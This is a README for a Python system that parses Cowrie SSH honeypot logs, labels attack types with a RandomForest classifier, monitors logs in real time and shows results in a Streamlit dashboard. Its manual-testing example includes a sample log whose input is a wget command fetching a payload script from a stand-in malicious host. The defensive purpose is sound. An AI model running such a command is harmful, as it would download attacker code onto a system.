# Cowrie SSH Honeypot Log Analysis System

A comprehensive Python-based system for analyzing Cowrie SSH honeypot logs with machine learning-powered attack detection and real-time monitoring capabilities.

## 🚀 Features

- **Intelligent Log Parsing**: Dynamic field extraction from JSON logs
- **Machine Learning Detection**: RandomForest classifier for attack type identification
- **Real-Time Monitoring**: Live log monitoring with instant attack classification
- **Interactive Dashboard**: Streamlit-powered visualization and analytics
- **Attack Classification**: Automatic labeling of brute force, reconnaissance, malware injection, and privilege escalation attacks
- **Data Export**: CSV and JSON export capabilities
- **Comprehensive Analytics**: Attack trends, IP analysis, and security insights

## 🏗️ Architecture

```
cowrie-analyzer/
├── log_parser.py          # JSON log parsing and database storage
├── dataset_builder.py     # Feature extraction and attack labeling
├── ml_model.py           # Machine learning model training and prediction
├── realtime_detector.py  # Real-time monitoring and classification
├── dashboard.py          # Streamlit visualization dashboard
├── main.py              # Menu-driven main interface
├── requirements.txt     # Python dependencies
└── README.md           # This file
```

## 📦 Installation

1. **Clone or download the project files**

2. **Install Python dependencies**:
   ```bash
   pip install -r requirements.txt
   ```

3. **Verify installation**:
   ```bash
   python main.py
   ```

## 🎯 Quick Start

### Method 1: Using the Main Interface (Recommended)

```bash
python main.py
```

Follow the menu-driven interface:
1. **Parse Logs** - Process Cowrie JSON logs
2. **Build ML Dataset** - Extract features and label attacks
3. **Train ML Model** - Create the attack classifier
4. **Run Real-Time Detector** - Monitor for live attacks
5. **Launch Dashboard** - View analytics and visualizations
6. **Test Pipeline** - Run complete pipeline with sample data

### Method 2: Individual Components

#### Parse Logs
```bash
python log_parser.py
```

#### Build ML Dataset
```bash
python dataset_builder.py
```

#### Train Model
```bash
python ml_model.py
```

#### Real-Time Detection
```bash
python realtime_detector.py
```

#### Launch Dashboard
```bash
streamlit run dashboard.py
```

## 📊 Dashboard Features

The Streamlit dashboard provides:

- **Real-time Metrics**: Total events, attacks, unique IPs, confidence scores
- **Attack Distribution**: Pie chart showing attack type breakdown
- **Timeline Analysis**: Hourly attack trends
- **IP Geolocation**: Top attacking IP addresses
- **Confidence Analysis**: ML model confidence distribution
- **Recent Attacks Table**: Latest detected threats
- **Top Statistics**: Most common IPs, usernames, passwords
- **Data Export**: Download processed data as CSV/JSON

Access the dashboard at `http://localhost:8501` after running `streamlit run dashboard.py`

## 🤖 Machine Learning Model

### Attack Types Detected

1. **Brute Force Attack**: Multiple failed login attempts
2. **Reconnaissance**: System information gathering commands
3. **Malware Injection**: Download and execution attempts
4. **Privilege Escalation**: Attempts to gain higher privileges

### Features Used

- **Temporal**: Hour, day of week, weekend indicator
- **Network**: IP addresses, ports, protocol information
- **Authentication**: Username/password patterns and strength
- **Command Analysis**: Input length, command types, patterns
- **Session Analysis**: Activity counts and duration

### Model Performance

The RandomForest classifier typically achieves:
- **Accuracy**: 85-95% on test data
- **Cross-validation**: Consistent performance across folds
- **Feature Importance**: Automatic selection of most relevant features

## 🔧 Configuration

### Default Paths

- **Log File**: `/home/honeypot/honeypot/var/log/cowrie/cowrie.json`
- **Database**: `cowrie_logs.db`
- **Model**: `attack_classifier.pkl`
- **Datasets**: `cowrie_dataset.csv`, `ml_dataset.csv`

### Custom Configuration

Use the Settings menu in the main interface or modify paths directly in the code:

```python
system = CowrieAnalysisSystem()
system.log_path = "/custom/path/to/cowrie.json"
system.db_path = "custom_database.db"
```

## 📊 Database Schema

### cowrie_logs
- `id`: Primary key
- `timestamp`: Log timestamp
- `eventid`: Cowrie event identifier
- `src_ip`, `src_port`: Source information
- `dst_ip`, `dst_port`: Destination information
- `session`: Session identifier
- `username`, `password`: Authentication attempts
- `input`, `command`: Command information
- `raw_log`: Original JSON log entry

### classified_attacks
- `id`: Primary key
- `log_id`: Foreign key to cowrie_logs
- `attack_type`: Predicted attack category
- `confidence`: Model confidence score
- `detected_at`: Classification timestamp

## 🧪 Testing

### Sample Data Generation

The system can generate sample data for testing:

```bash
python main.py
# Select option 6: "Test Pipeline with Sample Data"
```

### Manual Testing

```python
from ml_model import AttackClassifier

classifier = AttackClassifier()
classifier.load_model()

# Test prediction
sample_log = {
    'timestamp': '2024-01-15T10:30:45Z',
    'eventid': 'cowrie.command.input',
    'src_ip': '192.168.1.100',
    'input': 'wget http://malicious.com/payload.sh'
}

prediction = classifier.predict_attack_type(sample_log)
print(f"Attack: {prediction['attack_type']}")
print(f"Confidence: {prediction['confidence']:.3f}")
```

## 🚨 Real-Time Detection

The real-time detector monitors log files using the `watchdog` library:

- **File Monitoring**: Watches for new entries in Cowrie logs
- **Instant Classification**: Processes new logs immediately
- **Database Storage**: Stores results in SQLite database
- **Alert Logging**: Logs significant attacks to console
- **Interactive Mode**: Command interface for monitoring

### Real-Time Commands

- `simulate` - Generate test attacks
- `status` - Show detection status
- `stats` - Display attack statistics
- `quit` - Stop monitoring

## 📈 Performance Optimization

### Database Optimization
- Indexed columns for faster queries
- Batch insertions for large datasets
- Connection pooling for concurrent access

### ML Model Optimization
- Feature selection using RandomForest importance
- Hyperparameter tuning with GridSearchCV
- Cached encoders for consistent predictions

### Memory Management
- Streaming log processing for large files
- Chunked database operations
- Efficient data structures

## 🔍 Troubleshooting

### Common Issues

1. **No log file found**
   - Use sample data generation in the main menu
   - Verify Cowrie is logging to the correct path

2. **Model training fails**
   - Ensure sufficient data is available (minimum 100 entries)
   - Check data quality and completeness

3. **Dashboard not loading**
   - Verify Streamlit installation: `pip install streamlit`
   - Check port availability (default: 8501)

4. **Real-time detection not working**
   - Ensure log file exists and is writable
   - Check file permissions
   - Verify model is trained

### Debug Mode

Enable debug logging:

```python
import logging
logging.basicConfig(level=logging.DEBUG)
```

## 📝 Contributing

1. Fork the repository
2. Create a feature branch
3. Make your changes
4. Add tests if applicable
5. Submit a pull request

## 📄 License

This project is provided as-is for educational and research purposes. Feel free to modify and adapt for your needs.

## 🆘 Support

For issues and questions:
1. Check the troubleshooting section
2. Review log files for error messages
3. Use the "System Status" menu for diagnostic information
4. Test with sample data to isolate issues

## 🔮 Future Enhancements

- **Advanced ML Models**: Deep learning for complex pattern detection
- **Geo-location Analysis**: IP geolocation and mapping
- **Alert System**: Email/SMS notifications for critical attacks
- **API Interface**: REST API for integration with other systems
- **Distributed Processing**: Multi-node processing for large datasets
- **Advanced Visualization**: 3D network graphs and interactive maps

---

**Happy Analyzing! 🛡️**